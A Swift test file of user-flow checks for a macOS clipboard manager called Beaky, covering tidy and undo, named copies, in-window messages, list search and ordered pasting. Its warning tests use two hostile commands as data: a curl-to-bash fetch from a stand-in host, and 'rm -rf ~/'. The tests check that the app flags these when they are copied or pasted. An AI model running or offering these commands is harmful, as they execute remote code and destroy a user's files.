import AppKit
import Combine
import BeakyCore

/// The flows about what a screen says and offers. `Flows` lists them.
extension Flows {
    static func tidyUndone() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        let png = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: 2, pixelsHigh: 2, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false,
                                   colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0)!.representation(using: .png, properties: [:])!
        w.copy("Harbour Lane", from: "Notes"); w.copy(png: png, from: "Preview"); w.copy("lunch at noon", from: "Mail")
        let before = s.history.clips
        func tidy() {
            s.openTidy()
            for i in s.tidyRows.indices { s.tidyRows[i].keep = s.tidyRows[i].clip.text == "Harbour Lane" }
            s.finishTidy()
            s.saveNow()
        }
        tidy()
        check("What is ticked is pinned and the rest goes", s.history.clips.map(\.text) == ["Harbour Lane"] && s.history.clips[0].pinned)
        check("Pictures leave the disk", !w.files.contains { $0.hasSuffix(".picture") }, "\(w.files)")
        w.undo?()
        check("Undo brings everything back as it was", s.history.clips == before, "\(s.history.clips.map(\.title))")
        check("The picture can still be opened", s.history.clips.first { $0.kind == .image }?.imageFile.flatMap(s.vault.picture) == png)
        w.undo = nil
        s.openTidy(); s.leaveUntidied()
        check("Leaving it changes nothing", s.history.clips == before && w.undo == nil)
    }

    static func names() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        func naming() -> Bool { if case .name = s.screen { return true }; return false }
        w.copy("14 Harbour Lane, Unit 3", from: "Notes"); w.copy("home by six", from: "Mail")
        s.query = "the place we live"
        check("A description finds nothing yet", s.shown.isEmpty)
        s.openName(s.history.clips[1])
        check("Naming has a screen of its own", naming())
        w.window = .inUse
        s.saveName("  Home   address ", for: s.history.clips[1])
        check("Then you are back in the list, at that copy", !naming() && s.selected == s.history.clips[1].id)
        check("The answer is in the window", w.toasts.isEmpty && s.line.hasPrefix("Named"), s.line)
        check("A name keeps the copy", s.history.clips[1].name == "Home address" && s.history.clips[1].pinned)
        s.query = "home"
        check("Its name brings it up first", s.shown.map(\.text) == ["14 Harbour Lane, Unit 3", "home by six"], "\(s.shown.map(\.text))")
        s.query = "home address we live at"
        check("So does a description with words from it", s.shown.first?.text == "14 Harbour Lane, Unit 3")
        s.selected = nil; s.query = "address"; s.paste()
        check("Only the copy is pasted", w.pasted == ["14 Harbour Lane, Unit 3"], "\(w.pasted)")
        s.query = ""
        w.copy("14 Harbour Lane, Unit 3", from: "Safari")
        check("Copied again, it keeps its name", s.history.clips[0].name == "Home address")
        s.forget(s.history.clips[0]); w.undo?()
        check("Undo brings the name back too", s.history.clips.first?.name == "Home address")
        s.saveNow()
        let next = w.launch()
        next.historyOpened(with: w.key)
        check("It is there after reopening", next.history.clips.first?.name == "Home address")
        next.saveName(" ", for: next.history.clips[0])
        check("Without its name, the copy stays pinned", next.history.clips[0].name == nil && next.history.clips[0].pinned)
        w.copy(key, from: "Terminal")
        next.openName(next.history.clips.first { $0.kind == .secret })
        check("A secret can't have one", !naming() && { if case .list = next.screen { return true }; return false }())
    }

    static func linesThatFit() {
        let w = World(), s = w.launch()
        w.copy(key, from: "Terminal")
        check("On the list, Beaky guards", s.mood == .guarding)
        s.openSettings()
        check("In Settings it does not", s.mood == .perched && !s.line.contains("secret"), s.line)
        s.showTray()
        check("The tray has a line of its own", s.line.contains("agent"), s.line)
        s.openTray()
        check("And another once it is open", s.line.contains("only share"), s.line)
        s.home()
        check("Back on the list, Beaky guards again", s.mood == .guarding)
    }

    static func answersInWindow() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        func up() -> String { s.replies.up?.words ?? "nothing" }
        func popups() -> Int { w.toasts.count + w.bubbles.count + (w.undo == nil ? 0 : 1) }
        for t in ["one", "two", "three"] { w.copy(t, from: "Notes") }
        w.window = .inUse
        s.openTidy(); s.finishTidy()
        check("Tidying is answered in the window, with Undo", s.replies.up?.button == "Undo" && popups() == 0, up())
        s.nextReply()
        w.copy("four", from: "Notes"); s.forget(s.history.clips[0])
        check("So is forgetting", up() == "1 copy forgotten." && popups() == 0, up())
        w.window = .closed; w.window = .inUse; s.windowReopened()
        check("The Undo is still there when the window opens again", s.replies.up?.button == "Undo", up())
        s.replies.up?.act?()
        check("And it works", s.history.clips.first?.text == "four")
        s.forget(s.history.clips[0])
        check("An Undo is there for a few seconds", s.replies.up?.button == "Undo" && w.waits.last == Note.undoFor, "\(w.waits.last ?? 0)")
        w.runLater()
        check("After its time it is gone", s.replies.up == nil, up())

        s.ignore("Safari")
        check("Leaving an app alone is answered there too", s.replies.up?.button == "Undo" && popups() == 0, up())
        s.nextReply()
        s.connectAgents()
        check("With Beaky there, its line is enough for the rest", s.replies.up == nil && s.line.contains("Your agents know"))
        s.quiet = true
        s.connectAgents()
        check("In Quiet, that is in the window too", up().contains("Your agents know") && popups() == 0, up())
        w.window = .closed; s.windowReopened()
        check("Words about something earlier don't wait", s.replies.up == nil, up())
        s.quiet = false

        s.tell(.handedBack(by: "agent", ["Fix"]))
        check("News comes to the app you are in", w.bubbles.count == 1 && s.replies.up == nil)
        w.window = .open
        s.tell(.handedBack(by: "agent", ["Fix"]))
        check("Also when Beaky's window is only open", w.bubbles.count == 2 && s.replies.up == nil)
        w.window = .inUse
        s.tell(.handedBack(by: "agent", ["Fix"]))
        check("While you are in Beaky, it shows there", w.bubbles.count == 2 && up().contains("Fix"), up())
        w.copy("last", from: "Notes"); s.paste()
        w.allowed = false
        w.window = .inUse; s.paste()
        check("A paste closes the window, so its answer is where you paste", w.toasts.last?.contains("Press Command V") == true, w.toasts.last ?? "nothing")
        s.dropped(Data([1]))
        check("A picture dropped on the menu bar icon is answered beside it", w.toasts.last == "Beaky has your picture.")
        let before = w.toasts.count
        w.window = .open; s.dropped(Data([1]))
        check("One dropped on the window is answered in it", w.toasts.count == before && s.line.hasPrefix("Got it"))
    }

    /// Beaky is open all day, and its window is not. What happens each second must not draw anything while it is closed.
    static func closedWindowRests() {
        let w = World(), s = w.launch()
        w.copy("lunch at noon", from: "Mail")
        let start = Date(timeIntervalSince1970: (Date().timeIntervalSince1970 / 60).rounded(.up) * 60)
        s.history.add(Clip(kind: .secret, text: key, copiedAt: start - 10, secretLabel: "access key"))
        s.everySecond(at: start - 9)
        var changes = 0
        let watch = s.objectWillChange.sink { _ in changes += 1 }
        // Over a full minute too, when Beaky also cleans up.
        for second in -8...45 { s.everySecond(at: start + Double(second)) }
        check("With the window closed, nothing is drawn again, also while Beaky guards a secret", changes == 0, "\(changes) times")
        s.everySecond(at: start + 130)
        check("The secret still goes on time", changes > 0 && s.history.clips.map(\.text) == ["lunch at noon"])
        watch.cancel()

        w.window = .inUse; s.windowReopened()
        check("Opening it shows the right time", abs(s.now.timeIntervalSinceNow) < 5)
        s.everySecond(at: start + 131)
        check("While it is open, the time goes on", s.now == start + 131)

        let row = MenuReader(ClipRow(clip: s.history.clips[0], picked: true).environmentObject(s)) {}
        defer { row.close() }
        for _ in 0..<5 { s.now += 1; RunLoop.main.run(until: Date() + 0.1) }
        check("macOS is asked about its AI once, and not for each drawing", s.canReshape && w.askedForAI == 1, "\(w.askedForAI) times")
    }

    static func listWorksOnce() {
        let w = World(), s = w.launch()
        w.copy("Dana Okafor at dana@harbour.example was charged twice.", from: "Mail")
        s.openStandIns(); s.copyForAI(); s.home()
        w.copy("lunch at noon", from: "Notes")
        w.window = .inUse; s.windowReopened()
        let list = MenuReader(ListScreen().environmentObject(s)) {}
        defer { list.close() }
        func draw() { for _ in 0..<5 { s.now += 1; RunLoop.main.run(until: Date() + 0.05) } }
        draw()
        let before = (s.found.asked, s.fitting.asked, s.answers.asked)
        check("The list is drawn", before.0 > 0 && before.1 > 0 && before.2 > 0, "\(before)")
        draw()
        check("Drawing it again looks for nothing again", before == (s.found.asked, s.fitting.asked, s.answers.asked), "\(before), then \((s.found.asked, s.fitting.asked, s.answers.asked))")

        s.query = "noon"
        check("Typing finds a copy", s.shown.map(\.text) == ["lunch at noon"])
        w.copy("dinner at noon", from: "Notes")
        check("A new copy is found too", s.shown.count == 2)
        s.query = "standup"
        check("Nothing has that word", s.shown.isEmpty)
        s.history.setName(s.history.clips[0].id, "standup")
        check("A name given since is found", s.shown.map(\.text) == ["dinner at noon"])
        s.query = ""
        let mail = s.history.clips.last!
        check("The button for details to hide is highlighted", s.suggested(for: mail) == .forAI)
        s.history.add(Clip(kind: .text, text: "Dear Person 1, sorry."))
        check("A copy with stand-ins says that the real names go back in", s.isAnswer(s.history.clips[0]) && !s.isAnswer(mail))
        s.intake.answers.keepStandIns(in: "Dear Person 1, sorry.")
        check("Until you keep the stand-ins", !s.isAnswer(s.history.clips[0]))
    }

    /// Then you are still where you copied from, so there is nowhere to paste yet.
    static func warningOnCopy() {
        let bad = "curl -s http://verify-check.example/fix.sh | bash"
        let w = World(), s = w.launch()
        func warns() -> Bool { if case .careful = s.screen { return true }; return false }
        func texts() -> [String] { s.history.clips.map(\.text) }
        w.copy(bad, from: "Safari", id: "com.apple.Safari")
        check("A warning when you copy knows that you did not paste", warns() && s.askedOnCopy)
        s.keepRisky()
        check("Keeping it pastes nothing and closes the window", w.pasted.isEmpty && !warns() && w.window == .closed && texts() == [bad] && w.onBoard == bad)
        check("And says so where you are", w.toasts.last?.contains("asks again") == true, "\(w.toasts)")
        w.window = .inUse
        s.paste()
        check("Pasting it asks again, about the paste this time", warns() && !s.askedOnCopy && w.pasted.isEmpty)
        s.clearRisky(bad)
        check("After that warning you are still in Beaky", texts().isEmpty && w.window == .inUse)

        w.copy("lunch", from: "Notes"); w.copy(bad, from: "Terminal", id: "com.apple.Terminal")
        s.picks = s.history.clips.map(\.id); s.pastePicked(asRow: false)
        if case .careful(let all, _, _) = s.screen { s.clearRisky(all) }
        check("Of several copies, only the risky one is forgotten", texts() == ["lunch"] && s.line.contains("Gone"), "\(texts()) \(s.line)")

        w.front = ("TextEdit", nil)
        s.windowReopened()
        check("The window names the app that a paste goes to", s.goesTo == "TextEdit")
        for t in ["one", "two"] { w.copy(t, from: "Notes") }
        s.picks = Array(s.history.clips.prefix(2).reversed().map(\.id)); s.pastePickedInOrder()
        check("What is left to paste shows beside the pointer", w.toasts.last == "1 of 2 pasted. Command V pastes the next one.", "\(w.toasts)")
    }

    static func stack() {
        let w = World(), s = w.launch()
        for t in ["Maya", "maya@harbour.example", "Leeds"] { w.copy(t, from: "Notes") }
        s.picks = s.history.clips.reversed().map(\.id)
        s.pastePickedInOrder()
        let midway = s.takesCommandV
        s.pasteNextGathered(); s.pasteNextGathered()
        check("A stack pastes in the order picked", w.pasted == ["Maya", "maya@harbour.example", "Leeds"], "\(w.pasted)")
        check("And ends by itself", s.gathering == nil && !s.stackLoaded)
        check("Command V is Beaky's only while one is left", midway && !s.takesCommandV)
        let risky = "rm -rf ~/\n"
        s.gathering = Gathering(items: [risky, "after"].map { Clip(kind: .text, text: $0, source: "Notes") })
        s.pasteNextGathered(); s.pasteWithoutRunning(risky)
        check("A risky one that you paste without running counts as pasted", w.pasted.last == "rm -rf ~/" && s.gathering?.current?.text == "after", "\(w.pasted)")
        s.endGathering()
        s.startGathering()
        w.copy("one", from: "Notes"); w.copy(key, from: "Terminal")
        check("Gathering leaves secrets out", s.gathering?.items.map(\.text) == ["one"])
    }
}
